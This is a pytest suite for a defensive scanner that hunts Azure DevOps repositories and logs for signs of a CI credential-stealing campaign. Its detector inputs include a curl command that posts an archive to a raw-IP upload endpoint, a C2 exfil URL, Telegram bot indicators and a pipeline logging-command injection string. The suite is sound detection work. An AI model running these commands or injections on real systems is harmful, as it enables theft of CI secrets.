"""wfx-loot: every checklist item against fixture repositories, a fake Azure DevOps API and log exports.

No test touches the network: Azure DevOps and the npm registry are httpx.MockTransport fakes, and the
read-only / no-Telegram guarantees are asserted on the recorded requests.
"""

from __future__ import annotations

import io
import json
import shutil
from datetime import datetime, timezone
from pathlib import Path

import httpx
import pytest

import wfx_fixtures as fx
from wfx_loot import outputs
from wfx_loot.ado import AzureDevOpsClient, RateLimitExhausted, ReadOnlyViolation
from wfx_loot.checklist import ITEMS
from wfx_loot.cli import main as cli_main
from wfx_loot.iocs import IOCError, compile_iocs, load_affected_csv, load_iocs
from wfx_loot.lockfiles import parse
from wfx_loot.logs import parse_subject
from wfx_loot.mask import defang, mask_text, refang
from wfx_loot.names import github_name, normalize_key, parse_ado, parse_org, parse_project
from wfx_loot.registry import RegistryClient
from wfx_loot.rules import analyze_pipeline, classify
from wfx_loot.scan import STATE_FILE, Scan, ScanConfig

pytestmark = pytest.mark.skipif(shutil.which("git") is None, reason="git is required for the fixture repositories")

SINCE = datetime(2026, 11, 10, tzinfo=timezone.utc)
UNTIL = datetime(2026, 12, 3, tzinfo=timezone.utc)
TOKEN = "oauth" + "q" * 49  # fake Azure DevOps Bearer token
ALL_IDS = {i.id for i in ITEMS}
REPO_IDS = {i.id for i in ITEMS if i.scope != "env"}
TOKEN_VARS = ("SYSTEM_ACCESSTOKEN", "TF_BUILD", "AGENT_TEMPDIRECTORY")


def _cfg(root: Path, **kw) -> ScanConfig:
    base = dict(since=SINCE, until=UNTIL, out_dir=root / "out", workers=2, work_dir=str(root / "work"))
    base.update(kw)
    return ScanConfig(**base)


def _status(rep: dict, repo: str) -> dict[str, dict]:
    r = next(x for x in rep["repos"] if x["repo"] == repo)
    return {row["id"]: row for row in r["checklist"]}


def capsys_text(fn) -> str:
    """stderr+stdout of fn(), which is expected to exit (argparse errors)."""
    import contextlib

    buf = io.StringIO()
    with contextlib.redirect_stderr(buf), contextlib.redirect_stdout(buf), pytest.raises(SystemExit):
        fn()
    return buf.getvalue()


def _findings(rep: dict, check: str, repo: str | None = None) -> list[dict]:
    fs = [f for r in rep["repos"] for f in r["findings"]] + rep["environment"]["findings"]
    return [f for f in fs if f["check"] == check and (repo is None or f.get("repo") == repo)]


@pytest.fixture(scope="module")
def infected(tmp_path_factory):
    root = tmp_path_factory.mktemp("wfx-infected")
    info = fx.build_infected(root / "infected")
    fx.build_tiny(root / "demo", upstream="appseed-projects5/demo")
    fx.build_tiny(root / "hopcli", upstream="samuelbanapour/hopcli")
    (root / "affected.csv").write_text(f"repo,version\n{fx.INFECTED},v2\nhttps://dev.azure.com/acme/web/_git/upstream-web,\n", encoding="utf-8")
    az = fx.FakeAzureDevOps()
    fx.ado_for_infected(az, info)
    reg_transport, reg_seen = fx.fake_registry()
    cfg = _cfg(root, orgs=[fx.ORG], locals=[f"{root / 'infected'}={fx.INFECTED}", str(root / "demo"), str(root / "hopcli")],
               token=TOKEN, ioc_files=[str(fx.extra_iocs(root, info))], affected_csv=str(root / "affected.csv"), fetch_logs=True,
               log_paths=fx.write_logs(root / "logs"), registry_lookups=True, ado_transport=az.transport(), registry_transport=reg_transport)
    report = Scan(cfg).run()
    return {"report": report, "az": az, "registry": reg_seen, "root": root, "info": info, "cfg": cfg}


@pytest.fixture(scope="module")
def clean(tmp_path_factory):
    root = tmp_path_factory.mktemp("wfx-clean")
    info = fx.build_clean(root / "clean")
    (root / "affected.csv").write_text("repo\nsomeone/else\n", encoding="utf-8")
    az = fx.FakeAzureDevOps()
    fx.ado_for_clean(az, info)
    reg_transport, reg_seen = fx.fake_registry()
    cfg = _cfg(root, orgs=[fx.ORG], locals=[f"{root / 'clean'}={fx.CLEAN}"], token=TOKEN, affected_csv=str(root / "affected.csv"),
               log_paths=[fx.write_clean_egress(root / "logs")], registry_lookups=True, ado_transport=az.transport(),
               registry_transport=reg_transport)
    return {"report": Scan(cfg).run(), "root": root, "registry": reg_seen, "az": az}


# ---------------------------------------------------------------------------- detection


def test_every_checklist_item_has_a_failing_fixture(infected):
    rep = infected["report"]
    failing = {row["id"] for r in rep["repos"] for row in r["checklist"] if row["status"] == "fail"}
    failing |= {row["id"] for row in rep["environment"]["checklist"] if row["status"] == "fail"}
    assert ALL_IDS - failing == set()
    assert rep["errors"] == []


def test_infected_repository_details(infected):
    rep, info = infected["report"], infected["info"]
    st = _status(rep, fx.INFECTED)
    assert {i for i in REPO_IDS - {"M1.2"} if st[i]["status"] != "fail"} == set()
    sandwich = _findings(rep, "M2.4", fx.INFECTED)
    assert sandwich and sandwich[0]["severity"] == "critical" and sandwich[0]["commit"] == info["payload"]
    assert sandwich[0]["data"]["revert_commit"] == info["revert"] and sandwich[0]["data"]["seconds"] == 40
    assert sandwich[0]["url"] == f"https://dev.azure.com/acme/web/_git/infected/commit/{info['payload']}"
    assert any(f["commit"] == info["payload"] for f in _findings(rep, "M2.10"))
    assert {f["version"] for f in _findings(rep, "M3.3")} == {"v5"}
    # v1 payload commit + v5 build id = re-compromised
    assert rep["summary"]["re_compromised"] == [fx.INFECTED]
    assert _findings(rep, "M8.5")[0]["severity"] == "critical"
    assert {"v1", "v5"} <= set(rep["summary"]["versions"])
    # Mirror of an affected GitHub repository (import request) and fork of a listed repository
    m11 = _findings(rep, "M1.1", fx.INFECTED)
    assert m11 and "webdriverio/selenium-standalone" in m11[0]["title"]
    assert _findings(rep, "M1.4", fx.INFECTED)[0]["severity"] == "high"
    assert any("webdriverio/selenium-standalone" in f["title"] for f in _findings(rep, "M1.5", fx.INFECTED))
    # Azure Pipelines evidence
    m25 = {f["title"] for f in _findings(rep, "M2.5", fx.INFECTED)}
    assert any("build-audit-x1y2z3.yml" in t for t in m25) and any("suspicious commit" in t for t in m25)
    assert any(f["severity"] == "critical" and "deleted" in f["title"] for f in _findings(rep, "M2.5", fx.INFECTED))
    # forged 'succeeded' by the build service (high) and the payload's own 'wfx' status (critical)
    assert {f["severity"] for f in _findings(rep, "M2.6", fx.INFECTED)} == {"high", "critical"}
    assert _findings(rep, "M2.7", fx.INFECTED)[0]["title"].startswith("Loot artifact 'wfx-loot-100'")
    assert {f["source"] for f in _findings(rep, "M2.8", fx.INFECTED)} >= {"git tree", "pipeline logs"}
    assert {f["source"] for f in _findings(rep, "M2.9", fx.INFECTED)} >= {"Azure DevOps run summary"}
    assert any(f["source"] == "pipeline logs" for f in _findings(rep, "M4.1", fx.INFECTED))
    assert any("bypass" in f["title"] for f in _findings(rep, "M9.6", fx.INFECTED))
    assert any("Force push" in f["title"] for f in _findings(rep, "M9.6", fx.INFECTED))
    assert any("forks" in f["title"] for f in _findings(rep, "M9.5", fx.INFECTED))
    assert {f["severity"] for f in _findings(rep, "M6.4")} == {"high"}
    assert _status(rep, "local/demo")["M1.2"]["status"] == "fail"
    assert _status(rep, "local/hopcli")["M1.1"]["status"] == "fail"
    assert rep["summary"]["verdict"] == "CRITICAL"


def test_stepsecurity_indicators(infected):
    """Indicators from StepSecurity's write-up (affected repositories and searches), in their Azure DevOps form."""
    rep, info = infected["report"], infected["info"]
    # Precursor wave: an exact campaign subject dated 25 Oct counts as campaign activity; its C2 is the v0 endpoint.
    pre = [f for f in _findings(rep, "M2.3", fx.INFECTED) if f["commit"] == info["precursor"]]
    assert pre and pre[0]["severity"] == "high" and "precursor wave" in pre[0]["detail"]
    assert any(f.get("version") == "v0" for f in _findings(rep, "M4.1", fx.INFECTED))
    # Probe PR: matched by its body, by the file it adds (git) and by that file's exact blob.
    m21 = [f["title"] for f in _findings(rep, "M2.1", fx.INFECTED)]
    assert any(t.startswith("Probe PR !8 ") for t in m21)
    assert any("docs/wfx-audit.md" in t and "exact campaign content" in t for t in m21)
    # Pipelines: 'Dependency Audit xxxx', a purged run next to the payload, stealer output in a run log.
    m25 = {f["title"]: f for f in _findings(rep, "M2.5", fx.INFECTED)}
    assert "Payload pipeline registered: 'Dependency Audit k3x9'" in m25
    gap = next(f for t, f in m25.items() if t.startswith("Run-number gap"))
    assert gap["severity"] == "critical" and "20261115.3 missing" in gap["title"] and gap["data"]["between"] == ["20261115.2", "20261115.4"]
    assert any(t.startswith("Stealer output") and "memscan_files" in t and f["severity"] == "critical" for t, f in m25.items())
    assert any("campaign description 'wfx'" in f["title"] and f["severity"] == "critical" for f in _findings(rep, "M2.6", fx.INFECTED))
    # Content: step-name pattern, payload strings, campaign Telegram bot.
    assert any("Restore cache k3x9" in f["title"] for f in _findings(rep, "M3.9", fx.INFECTED))
    m34 = " | ".join(f["title"] for f in _findings(rep, "M3.4", fx.INFECTED))
    assert "WF_TG_BOTS" in m34 and ".wfx-$$" in m34 and "WF_EXFIL_URL" in m34
    assert any(f["severity"] == "critical" and "campaign bot" in f["title"] for f in _findings(rep, "M5.3", fx.INFECTED))
    # Logs: an AWS role session named wfx-<pid>, and raw-IP egress on port 8081.
    sess = [f for f in _findings(rep, "M7.3") if "wfx-4242" in f["title"]]
    assert sess and sess[0]["severity"] == "critical" and sess[0]["data"]["events"] == ["AssumeRole", "ListBuckets"]
    assert any("on port 8081" in f["title"] for f in _findings(rep, "M4.3"))


def test_new_content_patterns():
    from wfx_loot.rules import ContentScanner

    sc = ContentScanner(load_iocs())

    def scan(path: str, text: str):
        return sc.scan(path, text.encode("utf-8"))

    yml = "name: Dependency Audit ab12\nsteps:\n  - script: echo hi\n    displayName: 'Restore cache zz99'\n  - script: npm audit\n    displayName: Run npm audit\n"
    titles = [h.title for h in scan("azure-pipelines.yml", yml)]
    assert "Campaign workflow / pipeline name 'Dependency Audit ab12'" in titles and "Injected step name 'Restore cache zz99'" in titles
    assert not [t for t in titles if "npm audit" in t]
    script = f"curl -X POST --data-binary @x.tgz http://{fx.RAW_IP}:8081/up\n"
    assert any(h.check == "M4.2" and "8081" in h.title for h in scan("scripts/up.sh", script))
    unknown = "8123456789:" + "A" * 35
    hits = [h for h in scan("scripts/t.sh", f"T1={unknown}\nT2={fx.CAMPAIGN_BOT}\n") if h.check == "M5.3"]
    assert [h.severity for h in hits] == ["critical", "high"]  # the campaign bot is reported even after an unrelated token
    assert any(h.check == "M3.7" for h in scan("package.json", '{"scripts": {"build": "bash .ci-7arkno.sh && tsc"}}'))


def test_text_indicators():
    """Free text (PR descriptions, comments, commit messages): every IOC kind of the campaign table, no look-alikes."""
    iocs = load_iocs()
    text = ("<!--WFX-BEGIN--> artifact wfx-loot-48213, ./.ci-a4oytg.sh, .github/workflows/build-audit-x1y2z3.yml, docs/wfx-audit.md, "
            f"key: wfx-linux-1, credential wfx-ci-deploy, http://{fx.C2_V2}:8080/exfil, chat {fx.CHAT}, bot {fx.CAMPAIGN_BOT}, WF_CALLBACK, 7e98da49")
    hits = {h.item: h for h in iocs.text_indicators(text)}
    assert set(hits) == {"M2.9", "M2.7", "M3.1", "M2.1", "M2.8", "M7.4", "M4.1", "M5.1", "M5.3", "M3.4", "M3.3"}
    assert hits["M2.9"].severity == "critical" and hits["M7.4"].label == "federated credential wfx-ci-deploy"
    assert "[.]" in hits["M4.1"].label and fx.CAMPAIGN_BOT.split(":")[1] not in hits["M5.3"].label  # defanged, masked
    benign = "LGTM. wfx-loot-report.html, chore/refactor, foo.ci-abcdef.sh, build-audit-notes.md, the key: value pair, 7e98da490"
    assert iocs.text_indicators(benign) == []
    assert iocs.commit_subject(" ci: cleanup ") == "revert" and iocs.commit_subject("ci: refresh build cache") == "payload"
    assert iocs.commit_subject("ci: refresh build caches") is None
    assert iocs.git_notes["^ci-check-[0-9]{4}$"] == "attacker branch"
    # Watch-list words (git.keywords): case-insensitive, anywhere in the text.
    assert [(h.label, h.severity) for h in iocs.keyword_hits("feature/NNPS_sync")] == [("watch-list word 'nnps'", "high")]
    assert iocs.keyword_hits("snaps and nps") == [] and iocs.keyword_hits(None) == []
    extra = compile_iocs({"git": {"keywords": ["zeta", {"value": "omega", "severity": "medium", "note": "test"}]}})
    assert [(k.value, k.severity) for k in extra.keywords] == [("zeta", "high"), ("omega", "medium")]
    for bad in ([{"value": "x", "severity": "urgent"}], [{"severity": "high"}]):
        with pytest.raises(IOCError):
            compile_iocs({"git": {"keywords": bad}})


def test_pr_comment_threads(infected):
    """M2.11: the loot marker in a probe-PR comment and the persistence credential named in a review comment."""
    rep, az = infected["report"], infected["az"]
    m211 = {f["data"]["number"]: f for f in _findings(rep, "M2.11", fx.INFECTED)}
    assert m211[7]["severity"] == "critical" and "<!--WFX-BEGIN-->" in m211[7]["title"]
    assert m211[7]["url"].endswith("/pullrequest/7?discussionId=1") and m211[7]["actor"] == "probe-one@ext.test"
    assert "placeholder" not in json.dumps(rep)  # nothing after a loot marker is copied into the report
    assert set(m211[10]["data"]["indicators"]) == {"federated credential wfx-ci-backup", "loot artifact wfx-loot-100"}
    assert "comment on src/app.js" in m211[10]["title"]
    # Probe PRs are read first.
    read = [int(q.url.path.split("/")[-2]) for q in az.requests if q.url.path.endswith("/threads")]
    assert read[:2] == [8, 7] and set(read) == {7, 8, 9, 10}


def test_artifact_and_credential_names_in_files():
    from wfx_loot.rules import ContentScanner

    sc = ContentScanner(load_iocs())
    yml = "steps:\n- publish: $(Agent.TempDirectory)/out\n  artifact: wfx-loot-$(Build.BuildId)\n"
    assert any(h.check == "M2.7" and h.severity == "high" for h in sc.scan("azure-pipelines.yml", yml.encode()))
    tf = 'resource "azurerm_federated_identity_credential" "x" {\n  name = "wfx-ci-prod"\n}\n'
    assert any(h.check == "M7.4" and "wfx-ci-prod" in h.title for h in sc.scan("infra/main.tf", tf.encode()))
    assert not [h for h in sc.scan("scripts/r.sh", b"cp wfx-loot-report.json out/\n") if h.check == "M2.7"]


def test_exposure_mapping(infected):
    rep = infected["report"]
    r = next(x for x in rep["repos"] if x["repo"] == fx.INFECTED)
    exp = r["exposure"]
    names = {s["name"] for s in exp["secrets"]}
    assert {"NPM_TOKEN", "AWS_ACCESS_KEY_ID", "GCP_SA_KEY", "signing.p12", "prod-arm", "aws-prod", "DEPLOY_KEY"} <= names
    assert {"cloud-aws", "cloud-azure", "npm", "cloud-gcp"} <= set(exp["classes"])
    assert exp["persist_credentials"] == [".azure-pipelines/deploy.yml"]
    assert exp["job_token"]["enforceJobAuthScope"] is False
    # the vstoken trust names this project; the unrestricted GitHub trust applies because the repo is imported from GitHub
    assert sorted(t["role"] for t in exp["cloud_trusts"]) == ["deploy", "legacy-gh"]
    m83 = _findings(rep, "M8.3", fx.INFECTED)
    assert m83 and m83[0]["severity"] == "high" and "prod-arm" in m83[0]["detail"]
    titles = {f["title"] for f in _findings(rep, "M8.2", fx.INFECTED)}
    assert any("persistCredentials" in t for t in titles) and any("every project" in t for t in titles)


def test_environment_items_from_logs(infected):
    rep = infected["report"]
    env = {row["id"]: row for row in rep["environment"]["checklist"]}
    for item in ("M4.3", "M5.7", "M7.1", "M7.2", "M7.3", "M7.4", "M7.5", "M7.6", "M7.7", "M9.7", "M9.8"):
        assert env[item]["status"] == "fail", item
    sev = {}
    for f in rep["environment"]["findings"]:
        sev[f["check"]] = max(sev.get(f["check"], "info"), f["severity"], key=["info", "medium", "high", "critical"].index)
    assert sev["M7.5"] == "critical" and sev["M9.8"] == "critical" and sev["M4.3"] == "critical" and sev["M9.7"] == "critical"
    # Workload identity events of the flagged project are attributed to it (sc://acme/web/aws-prod) ...
    m73 = [f for f in _findings(rep, "M7.3") if f["data"].get("attributed_project") == "acme/web"]
    assert m73 and {f["severity"] for f in m73} == {"high"} and "Azure DevOps OIDC" in m73[0]["title"]
    assert [f for f in _findings(rep, "M7.6") if f["data"].get("attributed_project") == "acme/web"]
    # ... and show up in the repository checklist of that project.
    st = _status(rep, fx.INFECTED)
    assert st["M7.3"]["status"] == "fail" and st["M7.4"]["status"] == "fail" and st["M9.7"]["status"] == "fail"
    # Audit-log policy bypass names the repository: it lands on the repository itself.
    assert any(f["source"].startswith("Azure DevOps audit log") for f in _findings(rep, "M9.6", fx.INFECTED))


def test_playbook_and_hardening(infected):
    rep = infected["report"]
    steps = {s["step"]: s for s in rep["playbook"]}
    assert [s["step"] for s in rep["playbook"]] == [1, 2, 3, 4, 5]
    assert all(steps[n]["status"] == "action" for n in steps)
    assert any("RE-COMPROMISED" in i for i in steps[2]["items"])
    hard = {h["id"]: h["status"] for h in next(r for r in rep["repos"] if r["repo"] == fx.INFECTED)["hardening"]}
    assert hard == {"H1": "fail", "H2": "fail", "H3": "fail", "H4": "fail", "H5": "fail", "H6": "fail", "H7": "fail"}
    assert [h["id"] for h in rep["hardening_guide"]] == ["H1", "H2", "H3", "H4", "H5", "H6", "H7"]


def test_clean_repository_passes_every_item(clean):
    rep = clean["report"]
    st = _status(rep, fx.CLEAN)
    not_pass = {i: (row["status"], row["note"]) for i, row in st.items() if i in REPO_IDS and row["status"] != "pass"}
    assert not_pass == {}
    assert st["M4.3"]["status"] == "pass" and st["M5.7"]["status"] == "pass"  # egress log supplied, nothing attributed
    assert rep["summary"]["verdict"] == "CLEAN", [(f["check"], f["title"]) for r in rep["repos"] for f in r["findings"] if f["severity"] != "info"]
    hard = {h["id"]: (h["status"], h["note"]) for h in rep["repos"][0]["hardening"]}
    assert {k: v for k, v in hard.items() if v[0] != "pass"} == {}
    assert all(s["status"] == "clear" for s in rep["playbook"])
    assert [q.url.path for q in clean["registry"]] == []  # nothing implicated: no registry lookups
    assert rep["errors"] == [] and rep["repos"][0]["errors"] == []


def test_missing_data_is_never_a_pass(tmp_path, monkeypatch):
    for var in TOKEN_VARS:
        monkeypatch.delenv(var, raising=False)
    fx.build_tiny(tmp_path / "tiny")
    rep = Scan(_cfg(tmp_path, locals=[str(tmp_path / "tiny")])).run()
    r = rep["repos"][0]
    assert r["repo"] == "local/tiny"
    st = {row["id"]: row for row in r["checklist"]}
    for item in ("M2.1", "M2.5", "M2.6", "M2.7", "M2.9", "M9.4", "M9.5", "M9.7", "M8.1"):
        assert st[item]["status"] == "na" and "Azure DevOps API" in st[item]["note"], item
    for item in ("M7.1", "M9.8", "M4.3"):
        assert st[item]["status"] == "na" and "log" in st[item]["note"], item
    assert st["M6.4"]["status"] == "na" and "registry" in st["M6.4"]["note"]
    assert st["M1.3"]["status"] == "na" and "csv" in st["M1.3"]["note"]
    assert st["M3.1"]["status"] == "pass" and st["M2.8"]["status"] == "pass"  # git content was scanned
    hard = {h["id"]: h["status"] for h in r["hardening"]}
    assert hard["H1"] == hard["H2"] == hard["H3"] == hard["H4"] == hard["H5"] == "na"


# ---------------------------------------------------------------------------- safety guarantees


def test_secrets_masked_in_every_output(infected, tmp_path):
    rep = infected["report"]
    token = fx.BOT_TOKEN
    masked = token[:4] + "*" * 8 + token[-4:]
    outputs.write_json(rep, tmp_path / "r.json")
    outputs.write_sarif(rep, tmp_path / "r.sarif")
    outputs.write_html(rep, tmp_path / "r.html")
    buf = io.StringIO()
    outputs.console(rep, buf, top=500)
    md = outputs.markdown_summary(rep)
    state = (infected["cfg"].out_dir / STATE_FILE).read_text(encoding="utf-8")
    texts = {p.name: p.read_text(encoding="utf-8") for p in tmp_path.iterdir()} | {"console": buf.getvalue(), "md": md, "state": state}
    for name, text in texts.items():
        assert token not in text, name
        assert token.split(":")[1] not in text, name
        assert fx.CAMPAIGN_BOT.split(":")[1] not in text, name
        assert "AKIAABCDEFGHIJKLMNOP" not in text, name
        assert TOKEN not in text, name
    assert masked in texts["r.json"]
    assert mask_text(f"/bot{token}/sendDocument") == f"/bot{masked}/sendDocument"
    pat = "a" * 76 + "AZDO" + "b" * 4
    assert pat not in mask_text(f"token={pat}") and pat not in mask_text(f"use {pat} here")


def test_only_get_requests_to_allow_listed_hosts(infected):
    reqs = infected["az"].requests
    assert reqs and {q.method for q in reqs} == {"GET"}
    assert {q.url.host for q in reqs} == {"dev.azure.com", "auditservice.dev.azure.com"}
    assert all(q.url.params.get("api-version") for q in reqs)
    assert {(q.method, q.url.host) for q in infected["registry"]} == {("GET", "registry.npmjs.org")}
    assert not any("telegram" in str(q.url) for q in reqs + infected["registry"])
    # the OAuth token travels as a Bearer header and never in a URL
    assert all(q.headers.get("authorization", "").startswith("Bearer ") for q in reqs)
    assert not any(TOKEN in str(q.url) for q in reqs)


def test_clients_refuse_writes_and_foreign_hosts():
    seen = []
    transport = httpx.MockTransport(lambda r: seen.append(r) or httpx.Response(200, json={}))
    az = AzureDevOpsClient("t", transport=transport)
    with pytest.raises(ReadOnlyViolation):
        az._client.post("https://dev.azure.com/acme/_apis/git/repositories", json={})
    with pytest.raises(ReadOnlyViolation):
        az.request("https://" + refang("api.telegram[.]org") + "/bot1/getMe")
    with pytest.raises(ReadOnlyViolation):
        az.request("http://dev.azure.com/acme/_apis/projects")  # https only
    with pytest.raises(ReadOnlyViolation):
        az.request("https://dev.azure.com.evil.test/acme/_apis/projects")
    reg = RegistryClient(transport=transport)
    with pytest.raises(RuntimeError):
        reg._client.get("https://" + refang("api.telegram[.]org") + "/x")
    with pytest.raises(RuntimeError):
        reg._client.put("https://registry.npmjs.org/x")
    assert seen == []


def test_client_auth_throttling_and_sign_in_pages():
    calls = []

    def handler(request: httpx.Request) -> httpx.Response:
        calls.append(request)
        if request.url.path.endswith("/throttled") and len(calls) == 1:
            return httpx.Response(429, headers={"Retry-After": "7"}, json={})
        if request.url.path.endswith("/signin"):
            return httpx.Response(203, text="<html>sign in</html>", headers={"content-type": "text/html"})
        return httpx.Response(200, json={"value": [{"n": len(calls)}]})

    slept = []
    az = AzureDevOpsClient("s3cr3t", bearer=True, transport=httpx.MockTransport(handler), sleep=slept.append)
    assert az.get(az.url("acme", "_apis/throttled"))["value"]
    assert slept and 6 <= slept[0] <= 8  # Retry-After honoured
    assert calls[0].headers["authorization"] == "Bearer s3cr3t"
    data, status = az.get_optional(az.url("acme", "_apis/signin"))
    assert data is None and status == 401  # 203 sign-in page = not authenticated
    with pytest.raises(RateLimitExhausted):
        AzureDevOpsClient("t", transport=httpx.MockTransport(lambda r: httpx.Response(429, headers={"Retry-After": "5000"})),
                          max_wait=60).get("https://dev.azure.com/acme/_apis/x")


def test_network_iocs_are_stored_defanged():
    text = (Path(__file__).resolve().parents[1] / "src" / "wfx_loot" / "iocs.yaml").read_text(encoding="utf-8")
    iocs = load_iocs()
    for ep in iocs.endpoints:
        assert ep.ip not in text and ep.defanged in text
    for dom in iocs.tg_domains:
        assert dom not in text and defang(dom) in text
    assert refang(defang("http://1.2.3.4:8080/x")) == "http://1.2.3.4:8080/x"


# ---------------------------------------------------------------------------- outputs


def test_sarif_report(infected):
    doc = outputs.sarif(infected["report"])
    assert doc["version"] == "2.1.0"
    rules = {r["id"] for r in doc["runs"][0]["tool"]["driver"]["rules"]}
    assert rules == ALL_IDS
    results = [res for run in doc["runs"] for res in run["results"]]
    assert {res["ruleId"] for res in results} <= rules
    assert {res["level"] for res in results} <= {"error", "warning", "note"}
    crit = next(res for res in results if res["ruleId"] == "M2.4")
    assert crit["level"] == "error" and crit["partialFingerprints"]["wfxLoot/v1"]
    sev = {r["id"]: r["properties"]["security-severity"] for r in doc["runs"][0]["tool"]["driver"]["rules"]}
    assert sev["M2.4"] == "9.5"
    json.dumps(doc)


def test_html_is_self_contained(infected):
    html = outputs.render_html(infected["report"])
    assert "<script" not in html.lower()
    assert "Content-Security-Policy" in html and "default-src 'none'" in html
    assert "✅" in html and "❌" in html and "Remediation playbook" in html and "Hardening guide" in html
    assert "Job token" in html and "Cloud token minting" in html and "GITHUB_TOKEN" not in html
    for i in ("M1.1", "M5.3", "M9.8"):
        assert f">{i}<" in html


def test_console_falls_back_to_ascii_and_neutralises_commands(infected):
    raw = io.BytesIO()
    stream = io.TextIOWrapper(raw, encoding="ascii", errors="strict")
    outputs.console(infected["report"], stream, top=500)
    stream.flush()
    text = raw.getvalue().decode("ascii")
    assert "VERDICT CRITICAL" in text and "[XX]" in text
    assert "PWNED" in text and "##vso[" not in text  # the injected commit message is printed, defused


def test_azure_pipelines_mode(infected, tmp_path):
    out = io.StringIO()
    summary = tmp_path / "summary.md"
    outputs.azure_pipelines(infected["report"], out, summary)
    lines = out.getvalue().splitlines()
    assert lines and all(line.startswith("##vso[") and line.count("##vso[") == 1 for line in lines)
    issues = [line for line in lines if line.startswith("##vso[task.logissue ")]
    assert issues and all(("type=error;" in line or "type=warning;" in line) for line in issues)
    assert any("sourcepath=.ci-a4oytg.sh" in line for line in issues)
    assert not any("variable=PWNED" in line for line in lines)  # repository text never forms a command
    assert lines[-1] == "##vso[task.setvariable variable=wfxLootVerdict;isOutput=true]CRITICAL"
    assert f"##vso[task.uploadsummary]{summary.resolve()}" in lines
    md = summary.read_text(encoding="utf-8")
    assert md.startswith("## wfx-loot: CRITICAL") and "| M2.4 |" in md and "❌" in md
    assert "<!--WFX" not in md and "##vso[" not in md


# ---------------------------------------------------------------------------- resume / CLI / org


def test_resume_after_throttling(tmp_path, monkeypatch):
    for var in TOKEN_VARS:
        monkeypatch.delenv(var, raising=False)
    fx.build_tiny(tmp_path / "a")
    fx.build_tiny(tmp_path / "b")
    cfg = _cfg(tmp_path, locals=[f"{tmp_path / 'a'}=acme/web/a", f"{tmp_path / 'b'}=acme/web/b"], workers=1)
    real = Scan.scan_target

    def flaky(self, t):
        if t.name == "acme/web/b":
            raise RateLimitExhausted(429, "throttled for 3600s")
        return real(self, t)

    monkeypatch.setattr(Scan, "scan_target", flaky)
    first = Scan(cfg).run()
    assert [r["repo"] for r in first["repos"]] == ["acme/web/a"]
    assert any("--resume" in e and "Azure DevOps throttling" in e for e in first["errors"])
    assert first["scan"]["inputs"]["pending"] == ["acme/web/b"]
    monkeypatch.setattr(Scan, "scan_target", real)
    cfg.resume = True
    second = Scan(cfg).run()
    got = {r["repo"]: r["resumed"] for r in second["repos"]}
    assert got == {"acme/web/a": True, "acme/web/b": False}
    assert second["errors"] == []
    a1 = next(r for r in first["repos"] if r["repo"] == "acme/web/a")
    a2 = next(r for r in second["repos"] if r["repo"] == "acme/web/a")
    assert a1["checklist"] == a2["checklist"]


def test_cli_scan_exit_codes_and_outputs(tmp_path, monkeypatch, capsys):
    for var in TOKEN_VARS:
        monkeypatch.delenv(var, raising=False)
    fx.build_clean(tmp_path / "clean")
    info = fx.build_infected(tmp_path / "infected")
    out = tmp_path / "out"
    assert cli_main(["scan", "--local", str(tmp_path / "clean"), "--out", str(out), "-q", "--format", "json,sarif,html"]) == 0
    assert {p.name for p in out.iterdir()} >= {"wfx-loot-report.json", "wfx-loot-report.sarif", "wfx-loot-report.html"}
    args = ["scan", "--local", f"{tmp_path / 'infected'}={fx.INFECTED}", "--out", str(tmp_path / "out2"), "-q", "--format", "console",
            "--iocs", str(fx.extra_iocs(tmp_path, info))]
    assert cli_main(args) == 1
    assert "VERDICT CRITICAL" in capsys.readouterr().out
    assert cli_main(args + ["--fail-on", "never"]) == 0
    capsys.readouterr()
    # Inside Azure Pipelines (TF_BUILD=True) the logging commands and run summary are emitted by default.
    monkeypatch.setenv("TF_BUILD", "True")
    assert cli_main(args + ["--fail-on", "never"]) == 0
    printed = capsys.readouterr().out
    assert "##vso[task.logissue type=error;" in printed and "##vso[task.setvariable variable=wfxLootVerdict;isOutput=true]CRITICAL" in printed
    assert (tmp_path / "out2" / "wfx-loot-summary.md").is_file()
    assert cli_main(["render", str(out / "wfx-loot-report.json"), "--format", "console"]) == 0
    assert cli_main(["scan", "--out", str(out)]) == 2  # nothing to scan


def test_cli_pipeline_token_from_environment_only(monkeypatch):
    from wfx_loot.cli import _pipeline_token, build_parser

    for var in TOKEN_VARS:
        monkeypatch.delenv(var, raising=False)
    monkeypatch.delenv("AZURE_DEVOPS_PAT", raising=False)
    assert _pipeline_token() is None
    monkeypatch.setenv("SYSTEM_ACCESSTOKEN", "job")
    assert _pipeline_token() == "job"  # the pipeline job token is a Bearer token
    monkeypatch.setenv("AZURE_DEVOPS_PAT", "pat")
    assert _pipeline_token() == "job"  # PAT environment variables are not consumed
    with pytest.raises(SystemExit):
        build_parser().parse_args(["scan", "--org", "acme", "--token", "x"])
    assert build_parser().parse_args(["scan", "--org", "acme", "--no-login"]).no_login


def test_demo_command(tmp_path, monkeypatch, capsys):
    for var in TOKEN_VARS:
        monkeypatch.delenv(var, raising=False)
    out = tmp_path / "demo"
    assert cli_main(["demo", "--out", str(out), "-q", "--format", "json,html,console"]) == 0
    printed = capsys.readouterr().out
    assert "SAMPLE DATA" in printed and "VERDICT CRITICAL" in printed
    rep = json.loads((out / "wfx-loot-report.json").read_text(encoding="utf-8"))
    assert rep["scan"]["demo"] is True and rep["errors"] == []
    assert sorted(r["repo"] for r in rep["repos"]) == ["acme/docs/clean", "acme/web/infected", "local/demo", "local/hopcli"]
    clean = _status(rep, "acme/docs/clean")
    assert {i: row["status"] for i, row in clean.items() if row["status"] != "pass"} == {}
    assert "SAMPLE DATA" in (out / "wfx-loot-report.html").read_text(encoding="utf-8")
    data = out / "sample-data"
    assert (data / "repos" / "infected" / ".git").is_dir() and (data / "logs" / "ado-audit.json").is_file()
    # The planted scripts carry the indicators but are inert: they exit on their first command.
    for script in (fx.PAYLOAD, fx.UPLOAD_SH, fx.PRECURSOR_SH):
        assert script.splitlines()[1] == fx.INERT.strip()
    # Rerunning replaces its own sample data; a folder it did not create is never deleted.
    assert cli_main(["demo", "--out", str(out), "-q", "--format", "json"]) == 0
    other = tmp_path / "other"
    (other / "sample-data").mkdir(parents=True)
    (other / "sample-data" / "keep.txt").write_text("mine", encoding="utf-8")
    assert cli_main(["demo", "--out", str(other), "-q"]) == 2
    assert (other / "sample-data" / "keep.txt").read_text(encoding="utf-8") == "mine"


def test_cli_checklist_and_iocs(capsys):
    assert cli_main(["checklist"]) == 0
    text = capsys.readouterr().out
    assert all(i in text for i in ALL_IDS)
    assert cli_main(["iocs"]) == 0
